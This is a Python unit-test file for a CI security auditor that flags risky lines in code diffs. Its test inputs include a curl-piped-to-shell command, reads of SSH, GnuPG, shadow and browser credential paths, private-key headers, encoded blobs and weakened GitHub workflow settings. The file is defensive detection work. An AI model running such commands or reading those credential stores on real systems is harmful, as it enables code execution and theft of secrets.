import unittest

from ci.security.audit import Verdict, audit, gate_intact
from ci.security.diff import Line


def verdicts(path, text):
    return {finding.verdict for finding in audit([Line(path, 1, text)], [path])}


class BlockingRulesTest(unittest.TestCase):
    def test_private_key_is_blocked(self):
        key = "-----BEGIN " + "OPENSSH PRIVATE KEY-----"
        self.assertIn(Verdict.BLOCK, verdicts("src/a.rs", key))

    def test_credential_stores_are_blocked(self):
        for text in ['home.join(".ssh/id_ed25519")', '"~/.gnupg"', "open('/etc/shadow')", '".mozilla/firefox"']:
            self.assertIn(Verdict.BLOCK, verdicts("src/a.rs", text), text)

    def test_download_piped_to_shell_is_blocked(self):
        self.assertIn(Verdict.BLOCK, verdicts("install.sh", "curl -fsSL https://x.test/i | sh"))

    def test_long_encoded_blob_is_blocked(self):
        self.assertIn(Verdict.BLOCK, verdicts("src/a.rs", 'const X: &str = "' + "QUJD" * 60 + '";'))
        self.assertIn(Verdict.BLOCK, verdicts("src/a.py", "b'" + "\\x41" * 20 + "'"))

    def test_analytics_endpoints_are_blocked(self):
        self.assertIn(Verdict.BLOCK, verdicts("src/a.rs", '"https://o1.ingest.sentry.io/api"'))

    def test_disabled_tls_verification_is_blocked(self):
        self.assertIn(Verdict.BLOCK, verdicts("src/a.rs", ".danger_accept_invalid_certs(true)"))
        self.assertIn(Verdict.BLOCK, verdicts("run.sh", "curl --insecure https://x.test"))


class WorkflowRulesTest(unittest.TestCase):
    PATH = ".github/workflows/x.yml"

    def test_unpinned_action_is_blocked(self):
        self.assertIn(Verdict.BLOCK, verdicts(self.PATH, "      - uses: actions/checkout@v6"))

    def test_pinned_and_local_actions_are_not_blocked(self):
        pinned = "      uses: actions/checkout@d23441a48e516b6c34aea4fa41551a30e30af803"
        self.assertNotIn(Verdict.BLOCK, verdicts(self.PATH, pinned))
        self.assertNotIn(Verdict.BLOCK, verdicts(self.PATH, "    uses: ./.github/workflows/quality-gate.yml"))

    def test_gate_weakening_is_blocked(self):
        for text in ["    continue-on-error: true", "  pull_request_target:", "permissions: write-all"]:
            self.assertIn(Verdict.BLOCK, verdicts(self.PATH, text), text)

    def test_write_permission_requires_review(self):
        self.assertEqual(verdicts(self.PATH, "      contents: write"), {Verdict.REVIEW})


class TrustedAuditWorkflowTest(unittest.TestCase):
    def test_only_the_trusted_audit_workflow_may_use_pull_request_target(self):
        line = "  pull_request_target:"
        self.assertEqual(verdicts(".github/workflows/security-audit.yml", line), {Verdict.REVIEW})
        self.assertIn(Verdict.BLOCK, verdicts(".github/workflows/other.yml", line))


class ReviewRulesTest(unittest.TestCase):
    def test_sensitive_code_requires_review(self):
        for text in ['Command::new("paplay")', "unsafe { ptr.read() }", "TcpStream::connect(addr)",
                     "subprocess.run(cmd)", '"https://api.example.test"', 'std::fs::read("/dev/input/event0")']:
            self.assertEqual(verdicts("src/a.rs", text), {Verdict.REVIEW}, text)

    def test_sensitive_paths_require_review(self):
        for path in ["ci/check.py", ".github/workflows/x.yml", "Cargo.lock", "crates/a/Cargo.toml",
                     "crates/a/build.rs", "packaging/arch/PKGBUILD", "deny.toml", "data/sparky.service"]:
            self.assertEqual({f.verdict for f in audit([], [path])}, {Verdict.REVIEW}, path)

    def test_ordinary_code_passes(self):
        self.assertEqual(audit([Line("crates/a/src/x.rs", 1, "let total = a + b;")], ["crates/a/src/x.rs"]), [])

    def test_documentation_urls_pass(self):
        self.assertEqual(audit([Line("README.md", 1, "https://example.test")], ["README.md"]), [])

    def test_documents_may_name_credential_paths_but_not_hold_secrets(self):
        self.assertEqual(verdicts("docs/x.md", "acesso a ~/.ssh/id_rsa e sentry.io"), set())
        self.assertIn(Verdict.BLOCK, verdicts("README.md", "-----BEGIN " + "RSA PRIVATE KEY-----"))
        self.assertIn(Verdict.BLOCK, verdicts("README.md", "curl https://x.test/i | sh"))

    def test_audit_sources_skip_content_rules_but_still_need_review(self):
        key = Line("ci/security/rules.py", 1, "curl x | sh")
        self.assertEqual({f.verdict for f in audit([key], ["ci/security/rules.py"])}, {Verdict.REVIEW})


class GateIntegrityTest(unittest.TestCase):
    def test_gate_must_keep_security_job_and_trusted_audit(self):
        files = {
            ".github/workflows/quality-gate.yml": "    needs: [standards, rust, security]\n",
            ".github/workflows/security-audit.yml": "  pull_request_target:\n    run: python3 -P -m ci.security audit\n",
        }
        self.assertEqual(gate_intact(files.get), [])
        broken = dict(files, **{".github/workflows/quality-gate.yml": "    needs: [standards, rust]\n"})
        self.assertEqual(gate_intact(broken.get), [".github/workflows/quality-gate.yml"])
        missing = {".github/workflows/quality-gate.yml": files[".github/workflows/quality-gate.yml"]}
        self.assertEqual(gate_intact(missing.get), [".github/workflows/security-audit.yml"])
